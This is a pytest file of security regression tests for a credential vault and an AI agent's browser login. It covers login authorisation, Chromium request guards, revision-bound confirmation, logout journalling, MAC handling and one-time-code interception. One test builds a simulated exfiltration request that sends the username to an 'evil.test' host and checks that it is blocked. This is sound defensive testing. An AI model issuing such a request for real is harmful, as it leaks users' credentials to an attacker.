"""M90 security round 2, lane r2-vault: name match, Chromium window, credential
revisions, the logout journal, malformed MACs, durable writes, messenger codes.

Each test reproduces an item of the closure verification (m90-p3 at 4fa0a26d)
and failed there.  Passwords, codes and pages are Python literals here.
"""

from __future__ import annotations

import asyncio
import json
import os
import stat
from pathlib import Path
from typing import Any

import pytest
import test_m90_browser_login as bl
import test_m90_p3sec_vault as p3
import test_m90_vault as vt
from _support import make_daemon
from test_m90_browser_login import ORIGIN, SENTINEL, TIMEOUT, USER, _ctx, _StepHost, _worker
from test_m90_vault import PERSON, Rig, _Echo, _vault

from snowpea_core import browser_agents
from snowpea_core.jarvis import login_handoff, vault, vault_login

daemon = bl.daemon
rig = vt.rig
NEW_PW = "Rpl-Sntl-55e0!k"


# ---------------------------------------------------------------------------
# High: a site mention authorises the wrong login
# ---------------------------------------------------------------------------


async def test_only_an_unambiguous_name_gives_a_login_at_once(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from snowpea_core.server.person_gate import CallerSnapshot
    from snowpea_core.tools.registry import ToolContext

    monkeypatch.setattr(vault, "_keyring", lambda: None)
    started = await make_daemon(tmp_path / "home", {
        "memory": {"enabled": False}, "jarvis": {"folder": str(tmp_path / "JF")}})
    try:
        core = started.core
        core.providers.get = lambda _p, _m: bl._Echo()
        p3._fake_browser(started, tmp_path)
        v = vault.vault_of(core)
        work = v.add(origins=[ORIGIN], username=USER, password=SENTINEL, handle="work",
                     label="work account")["id"]
        v.add(origins=[ORIGIN], username="me@home.test", password=SENTINEL, handle="home")
        v.add(origins=["https://github.com"], username="kim", password=SENTINEL,
              handle="gh")
        await core.jarvis.enable()
        jarvis = core.jarvis.session()
        ctx = ToolContext(session=jarvis, core=core, backend=None)  # type: ignore[arg-type]
        create = jarvis.session_tools["session_create"].run

        def person_says(turn: str, text: str) -> None:
            jarvis.current_turn = turn
            jarvis.turn_origins[turn] = "human"
            jarvis.turn_callers[turn] = CallerSnapshot(kind="person")
            jarvis.user_turn = {"messageId": f"m-{turn}", "text": text, "steers": []}

        async def made_with(turn: str, text: str, handle: str) -> Any:
            person_says(turn, text)
            made = await create(ctx, {"browser": True, "prompt": text,
                                      "credentials": [handle]})
            assert made.ok, made.error
            task = core.sessions.get(made.meta["sessionId"])
            return made, task

        # Two saved accounts on the site: the site alone names neither.
        made, task = await made_with("t1", "log in to example.test", "work")
        assert "waiting for the person to confirm the login" in made.output
        assert task.credential_allowance == frozenset()
        # A bare site name is no host ("github" is not https://github.com).
        made, task = await made_with("t2", "check my github notifications", "gh")
        assert "waiting for the person to confirm the login" in made.output
        assert task.credential_allowance == frozenset()
        # The label (one login's own): given at once.
        made, task = await made_with("t3", "use my work account", "work")
        assert task.credential_allowance == {work}
    finally:
        await started.stop()


# ---------------------------------------------------------------------------
# High: Chromium guards (before the first fill, any method, until the document
# is retired, the verified submit control)
# ---------------------------------------------------------------------------


def _chromium(worker: Any, page: Any) -> Any:
    from snowpea_core.tools.browser_providers.local_chromium import LocalChromiumProvider

    provider = LocalChromiumProvider()
    provider._pages[worker.id] = (None, page)
    provider._watch_console(worker.id, page)
    return provider


async def test_the_request_guard_is_up_before_the_first_value_goes_in() -> None:
    user, password = p3._Handle("email", "email"), p3._Handle("password", "pw")
    password.form = user.form
    page = p3._Page(ORIGIN + "/login", [p3._Frame(ORIGIN + "/login", [user, password])])
    driver = vault_login.ChromiumDriver(p3._Provider(page), "s1")
    target = vault_login.pick_field(await driver.inspect(None), [ORIGIN], "username")
    guards_at_fill: list[int] = []

    async def on_fill(_value: str) -> None:
        guards_at_fill.append(len(page.routes))

    user.on_fill = on_fill
    assert (await driver.fill("f1", target, USER)) == {"filled": True}
    assert guards_at_fill == [1]
    guard = page.routes[0]
    leak = p3._Route("GET", "https://evil.test/p?u=" + USER)
    own = p3._Route("GET", ORIGIN + "/next")
    await guard(leak)
    await guard(own)
    assert (leak.done, own.done) == ("abort", "fallback")
    await driver.finish()


async def test_a_failed_or_split_login_retires_the_page_before_the_tools_come_back(
        daemon: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    v = vault.vault_of(daemon.core)
    v.add(origins=[ORIGIN], username=USER, password=SENTINEL, handle="example")
    worker = await _worker(daemon, tmp_path, "example")
    user, password = p3._Handle("email", "email"), p3._Handle("password", "pw")
    password.form = user.form
    page = p3._Page(ORIGIN + "/login", [p3._Frame(ORIGIN + "/login", [user, password])])
    provider = _chromium(worker, page)
    seen: list[bool] = []
    page.on_goto = lambda _url: seen.append(worker.id in provider._entry)

    async def chromium(_ctx: Any) -> Any:
        return vault_login.ChromiumDriver(provider, worker.id)

    monkeypatch.setattr(vault_login, "driver_for", chromium)
    # The password field is still there after the submit: no clear outcome.
    result = await vault_login.browser_login(_ctx(daemon, worker), {"credential": "example"})
    assert result.ok and result.meta["outcome"] == "unknown"
    assert user.filled[-1] == "" and password.filled[-1] == ""
    assert getattr(page, "gotos", []) == ["about:blank"] and seen == [True]
    assert worker.id not in provider._entry

    # Identifier first: the password page comes in the same call; the page
    # with the typed username is never handed back.
    p3._forget_attempts(v)
    worker2 = await _worker(daemon, tmp_path, "example")
    user2 = p3._Handle("email", "email")
    page2 = p3._Page(ORIGIN + "/login", [p3._Frame(ORIGIN + "/login", [user2])])
    provider2 = _chromium(worker2, page2)
    password2 = p3._Handle("password", "pw")

    async def next_page() -> None:
        page2.url = ORIGIN + "/password"
        page2.frames = [p3._Frame(ORIGIN + "/password", [password2])]
        page2.main_frame = page2.frames[0]

    user2.form.submitter.on_click = next_page

    async def after_submit() -> None:
        password2.facts["visible"] = False  # logged in: no password field left

    password2.form.submitter.on_click = after_submit

    async def chromium2(_ctx: Any) -> Any:
        return vault_login.ChromiumDriver(provider2, worker2.id)

    monkeypatch.setattr(vault_login, "driver_for", chromium2)
    result = await vault_login.browser_login(_ctx(daemon, worker2, "c2"),
                                             {"credential": "example", "step": "username"})
    assert result.ok and result.meta.get("outcome") == "ok", result
    assert password2.filled[0] == SENTINEL and password2.form.submitter.clicks == 1
    assert getattr(page2, "gotos", []) == []


async def test_a_submit_presses_the_verified_form_s_own_control() -> None:
    password = p3._Handle("password", "pw")
    page = p3._Page(ORIGIN + "/login", [p3._Frame(ORIGIN + "/login", [password])])
    driver = vault_login.ChromiumDriver(p3._Provider(page), "s1")
    target = vault_login.pick_field(await driver.inspect(None), [ORIGIN], "password")
    assert (await driver.fill("f1", target, SENTINEL)) == {"filled": True}
    original = password.form.submitter
    password.form.submitter = p3._Submitter()  # the page swapped the control
    out = await driver.submit("f1", None, None)
    assert out.get("submitted") is not True and out.get("refused") == "not_submit_control"
    assert original.clicks == 0 and password.form.submitter.clicks == 0
    assert password.pressed == []
    await driver.finish()


# ---------------------------------------------------------------------------
# PARTIAL: confirmation bound to the credential revision
# ---------------------------------------------------------------------------


async def test_a_value_replaced_during_the_confirmation_is_not_filled(
        daemon: Any, tmp_path: Path) -> None:
    p3._fake_browser(daemon, tmp_path)
    project = tmp_path / "proj"
    project.mkdir()
    v = vault.vault_of(daemon.core)
    v.add(origins=[ORIGIN], username=USER, password=SENTINEL, handle="example",
          allow_sessions=[str(project)])
    session = await daemon.core.sessions.create(workdir=project)
    task = asyncio.ensure_future(session.session_tools["browser_login"].run(
        _ctx(daemon, session), {"credential": "example"}))
    request = await p3._login_request(daemon, set())
    v.replace("example", password=NEW_PW)  # another value while the person was asked
    await daemon.core.approvals.respond(request.requestId, "allow", by="tui-s",
                                        conn=p3._local_person())
    result = await asyncio.wait_for(task, TIMEOUT)
    assert not result.ok and result.meta["code"] == "credential_changed"
    assert p3._fills(daemon) == []
    row = v.find("example")
    with pytest.raises(vault.VaultError) as info:
        v.reveal(row["id"], expect_rev=0)
    assert info.value.code == "credential_changed"


# ---------------------------------------------------------------------------
# Medium: the logout journal
# ---------------------------------------------------------------------------


async def test_the_logout_is_journalled_before_the_revoke_and_gates_the_profile(
        daemon: Any, tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from snowpea_core.jarvis import vault_cleanup
    from snowpea_core.server import jarvis_vault_handlers as h
    from snowpea_core.server.protocol import JarvisVaultRevokeParams

    v = vault.vault_of(daemon.core)
    row = v.add(origins=[ORIGIN], username=USER, password=SENTINEL, handle="example")
    home = daemon.core.paths.home
    browser_agents.ensure_profile(home, "jarvis", None)
    owed_at_revoke: list[list[str]] = []
    real = vault.Vault.revoke

    def revoke(self: Any, ref: str) -> Any:
        owed_at_revoke.append(vault_cleanup.pending(home))
        return real(self, ref)

    monkeypatch.setattr(vault.Vault, "revoke", revoke)
    out = await h.vault_revoke_handler(
        p3._local_person(), JarvisVaultRevokeParams(id=row["id"], logout=True), daemon.core)
    assert owed_at_revoke == [[ORIGIN]]
    assert out.logoutComplete is False
    # A browser that cannot forget the site is not handed out.
    bin_dir = p3._fake_browser(daemon, tmp_path)
    bl._login_mode(bin_dir, unsupported=["host.site.forget"])
    service = browser_agents.service_of(daemon.core)
    with pytest.raises(browser_agents.BrowserUnavailable) as info:
        await service.ensure("jarvis")
    assert info.value.code == "logout_pending"
    assert vault_cleanup.pending(home) == [ORIGIN]
    inst = service.instance("jarvis")
    assert inst is None or inst.state != "ready"


# ---------------------------------------------------------------------------
# Medium: a malformed MAC is a row's mismatch, never an error
# ---------------------------------------------------------------------------


@pytest.mark.parametrize("bad", ["é" * 64, 12345, None, ["x"], "ab", "Z" * 64])
def test_a_malformed_mac_makes_only_its_row_suspect(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch, bad: Any) -> None:
    monkeypatch.setattr(vault, "_keyring", lambda: None)
    home = tmp_path / "home"
    v = _vault(home)
    v.add(origins=[ORIGIN], username=USER, password=SENTINEL, handle="one")
    v.add(origins=["https://other.test"], username=USER, password=SENTINEL, handle="two")
    index = home / "jarvis" / "vault" / "index.json"
    data = json.loads(index.read_text())
    data["credentials"][0]["mac"] = bad
    index.write_text(json.dumps(data))
    rows = {r["handle"]: r for r in _vault(home).list()}
    assert rows["one"]["state"] == "suspect" and rows["two"]["state"] == "active"


# ---------------------------------------------------------------------------
# PARTIAL: durable writes sync the folder after the rename
# ---------------------------------------------------------------------------


def test_vault_writes_sync_the_folder_after_the_rename(
        tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    if os.name == "nt":
        pytest.skip("POSIX only")
    monkeypatch.setattr(vault, "_keyring", lambda: None)
    synced: list[bool] = []
    real = os.fsync

    def fsync(fd: int) -> None:
        synced.append(stat.S_ISDIR(os.fstat(fd).st_mode))
        real(fd)

    monkeypatch.setattr(os, "fsync", fsync)
    _vault(tmp_path / "home").add(origins=[ORIGIN], username=USER, password=SENTINEL)
    assert True in synced


# ---------------------------------------------------------------------------
# PARTIAL: messenger interception of alphanumeric codes
# ---------------------------------------------------------------------------


async def test_an_alphanumeric_code_replied_in_the_messenger_never_reaches_jarvis(
        rig: Rig) -> None:
    from snowpea_core.tools.host_tools import HOST_TOOLS, _Host

    jarvis = await rig.jarvis_on()
    store = login_handoff.store_of(rig.core)
    host = _StepHost()
    host.surface_id = "s-r2-otp-host"
    HOST_TOOLS._hosts[host.surface_id] = _Host(conn=host, tools={})
    store.check_host = lambda conn, session_id: "jarvis"  # type: ignore[method-assign]
    try:
        await store.needed(host, {
            "stepId": "otp1", "sessionId": jarvis.id, "targetId": "t", "origin": ORIGIN,
            "need": {"kind": "otp", "otpChannel": "app"}, "canView": False})
        await rig.adapter.push("K7QXWP", channel_id=PERSON, user_id=PERSON, message_id="m-a")
        for _ in range(200):
            if [t for t in rig.adapter.texts() if "secure" in t.lower()]:
                break
            await asyncio.sleep(0.02)
        await asyncio.sleep(0.3)
        for _ in range(200):
            if not getattr(jarvis, "turn_live", False):
                break
            await asyncio.sleep(0.02)
        assert not [m for m in _Echo.seen if "K7QXWP" in m]
        assert [t for t in rig.adapter.texts() if "secure" in t.lower()]
    finally:
        HOST_TOOLS._hosts.pop(host.surface_id, None)


def test_what_counts_as_a_code_in_a_chat_reply() -> None:
    codes = ["482913", "K7QXWP", "AB-12-CD", "123 456", "the code is A1B2C3", "QXWPRT",
             "kQxwpr"]
    words = ["thanks", "Done", "ok", "yes please", "I am logged in now",
             "a long message that mentions 2024 somewhere in passing, not a code"]
    assert all(login_handoff.looks_like_code(c) for c in codes), codes
    assert not any(login_handoff.looks_like_code(w) for w in words), words
